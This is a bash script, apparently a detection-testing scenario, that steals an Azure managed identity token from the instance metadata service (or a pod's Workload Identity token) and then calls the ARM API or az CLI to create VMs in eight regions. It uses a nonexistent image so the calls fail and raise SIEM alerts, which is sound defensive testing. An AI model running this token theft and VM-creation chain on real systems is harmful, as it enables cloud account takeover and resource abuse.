#!/bin/bash

# Define the Azure IMDS endpoint
IMDS_IP="169.254.169.254"
AZURE_IMDS_TOKEN_URL="http://${IMDS_IP}/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
AZURE_IMDS_INSTANCE_URL="http://${IMDS_IP}/metadata/instance?api-version=2021-02-01"

# Perform raw IMDS token requests to generate detection signals.
# These direct curl calls hit the Azure IMDS endpoint and are visible to runtime
# security monitoring, independently of whether they succeed or not.

# Retrieve Azure managed identity token via IMDS (unauthenticated path — triggers detection)
curl --connect-timeout 5.0 -H "Metadata: true" "${AZURE_IMDS_TOKEN_URL}" || true

# Retrieve instance metadata
curl --connect-timeout 5.0 -H "Metadata: true" "${AZURE_IMDS_INSTANCE_URL}" || true

# Check for 'jq' dependency
if ! command -v jq &> /dev/null; then
    echo "Error: 'jq' is not installed. Please install it to parse the JSON response." >&2
    exit 1
fi

# Read the subscription, resource group and region from IMDS for later API calls
get_instance_metadata() {
    INSTANCE_META=$(curl -s -H "Metadata: true" "${AZURE_IMDS_INSTANCE_URL}" \
        --connect-timeout 2 --max-time 5)
    export AZURE_SUBSCRIPTION_ID=$(echo "$INSTANCE_META" | jq -r '.compute.subscriptionId // empty')
    export AZURE_RESOURCE_GROUP=$(echo "$INSTANCE_META" | jq -r '.compute.resourceGroupName // empty')
    export AZURE_LOCATION=$(echo "$INSTANCE_META" | jq -r '.compute.location // empty')

    if [ -z "$AZURE_SUBSCRIPTION_ID" ]; then
        echo "Could not read the subscription ID from Azure IMDS" >&2
        return 1
    fi
    echo "Subscription: ${AZURE_SUBSCRIPTION_ID}  Location: ${AZURE_LOCATION:-unknown}" >&2
}

# Function to retrieve the node's managed identity bearer token from Azure IMDS
get_azure_imds_token() {
    echo "Attempting to retrieve managed identity token from Azure IMDS..." >&2

    TOKEN_RESPONSE=$(curl -s -H "Metadata: true" "${AZURE_IMDS_TOKEN_URL}" \
        --connect-timeout 2 --max-time 5)

    if [ -z "$TOKEN_RESPONSE" ]; then
        echo "Failed to reach Azure IMDS endpoint" >&2
        return 1
    fi

    ACCESS_TOKEN=$(echo "$TOKEN_RESPONSE" | jq -r '.access_token // empty')
    if [ -z "$ACCESS_TOKEN" ] || [ "$ACCESS_TOKEN" = "null" ]; then
        echo "No access_token in IMDS response — the node may have no managed identity, or several" >&2
        return 1
    fi

    export AZURE_ACCESS_TOKEN="$ACCESS_TOKEN"

    echo "Successfully retrieved managed identity token from Azure IMDS" >&2
    return 0
}

# Function to exchange the pod's projected Workload Identity token for a bearer token.
# The AKS webhook sets these variables on pods labelled azure.workload.identity/use=true.
get_workload_identity_token() {
    if [ -z "$AZURE_CLIENT_ID" ] || [ -z "$AZURE_TENANT_ID" ] || [ ! -r "$AZURE_FEDERATED_TOKEN_FILE" ]; then
        echo "No Azure Workload Identity token is available in this pod" >&2
        return 1
    fi
    echo "Exchanging the pod's Workload Identity token..." >&2

    TOKEN_RESPONSE=$(curl -s --connect-timeout 5 --max-time 10 \
        "${AZURE_AUTHORITY_HOST:-https://login.microsoftonline.com/}${AZURE_TENANT_ID}/oauth2/v2.0/token" \
        --data-urlencode "grant_type=client_credentials" \
        --data-urlencode "client_id=${AZURE_CLIENT_ID}" \
        --data-urlencode "scope=https://management.azure.com/.default" \
        --data-urlencode "client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer" \
        --data-urlencode "client_assertion@${AZURE_FEDERATED_TOKEN_FILE}")

    ACCESS_TOKEN=$(echo "$TOKEN_RESPONSE" | jq -r '.access_token // empty')
    if [ -z "$ACCESS_TOKEN" ]; then
        echo "Token exchange failed: $(echo "$TOKEN_RESPONSE" | jq -r '.error // "no response"')" >&2
        return 1
    fi

    export AZURE_ACCESS_TOKEN="$ACCESS_TOKEN"
    echo "Successfully retrieved a token through Azure Workload Identity" >&2
    return 0
}

# Prefer the node identity from IMDS; fall back to the pod's own Workload Identity
if ! get_azure_imds_token && ! get_workload_identity_token; then
    echo "Error: Could not retrieve an Azure token from IMDS or Workload Identity."
    exit 1
fi

if ! get_instance_metadata; then
    exit 1
fi

VM_SIZE="Standard_D4s_v3"
# Attempt to create VMs across multiple Azure regions to demonstrate resource abuse.
# We use a non-existent image reference so the call will fail after generating an
# Activity Log entry that Datadog Cloud SIEM / Microsoft Defender can detect.
LOCATIONS=('eastus' 'westeurope' 'eastasia' 'australiaeast' 'brazilsouth' 'canadacentral' 'japaneast' 'southeastasia')
FAKE_IMAGE_ID="/subscriptions/${AZURE_SUBSCRIPTION_ID}/resourceGroups/nonexistent/providers/Microsoft.Compute/images/nonexistent-image"

echo "Attempting to create Azure VMs with size ${VM_SIZE} using stolen managed identity token..."
echo ""

# Check for Azure CLI
if ! command -v az &> /dev/null; then
    echo "Azure CLI is not installed. Falling back to ARM REST API calls..."

    # Use the raw ARM REST API so the scenario works without az CLI installed in the pod
    ARM_BASE="https://management.azure.com/subscriptions/${AZURE_SUBSCRIPTION_ID}"

    for LOCATION in "${LOCATIONS[@]}"; do
        echo "Attempting ARM VM create call targeting ${LOCATION}..."
        RG_NAME="playground-abuse-${LOCATION}"
        VM_NAME="abuse-vm-${LOCATION}"

        RESPONSE=$(curl -s -o /dev/null -w "%{http_code}" \
            -X PUT \
            -H "Authorization: Bearer ${AZURE_ACCESS_TOKEN}" \
            -H "Content-Type: application/json" \
            --connect-timeout 5 --max-time 10 \
            "${ARM_BASE}/resourceGroups/${RG_NAME}/providers/Microsoft.Compute/virtualMachines/${VM_NAME}?api-version=2023-09-01" \
            -d "{
              \"location\": \"${LOCATION}\",
              \"properties\": {
                \"hardwareProfile\": {\"vmSize\": \"${VM_SIZE}\"},
                \"storageProfile\": {
                  \"imageReference\": {\"id\": \"${FAKE_IMAGE_ID}\"}
                },
                \"osProfile\": {
                  \"computerName\": \"${VM_NAME}\",
                  \"adminUsername\": \"azureuser\",
                  \"adminPassword\": \"Placeholder!1\"
                },
                \"networkProfile\": {
                  \"networkInterfaces\": []
                }
              }
            }")

        echo "ARM response for ${LOCATION}: HTTP ${RESPONSE}"
    done
    exit 0
fi

# Loop through Azure regions using az CLI
for LOCATION in "${LOCATIONS[@]}"; do
    echo "Attempting to create ${VM_SIZE} VM in ${LOCATION}..."

    LAUNCH_OUTPUT=$(az vm create \
        --resource-group "${AZURE_RESOURCE_GROUP:-playground}" \
        --name "abuse-vm-${LOCATION}" \
        --image "${FAKE_IMAGE_ID}" \
        --size "${VM_SIZE}" \
        --location "${LOCATION}" \
        --no-wait \
        2>&1)

    if [ $? -eq 0 ]; then
        echo "VM create request submitted in ${LOCATION} (async)"
    else
        ERROR=$(echo "$LAUNCH_OUTPUT" | grep -oP '(?<="code": ")[^"]+' | head -1)
        if [ -n "$ERROR" ]; then
            echo "VM create failed in ${LOCATION}: ${ERROR}"
        else
            echo "Error creating VM in ${LOCATION}. Check output for details."
        fi
    fi
done
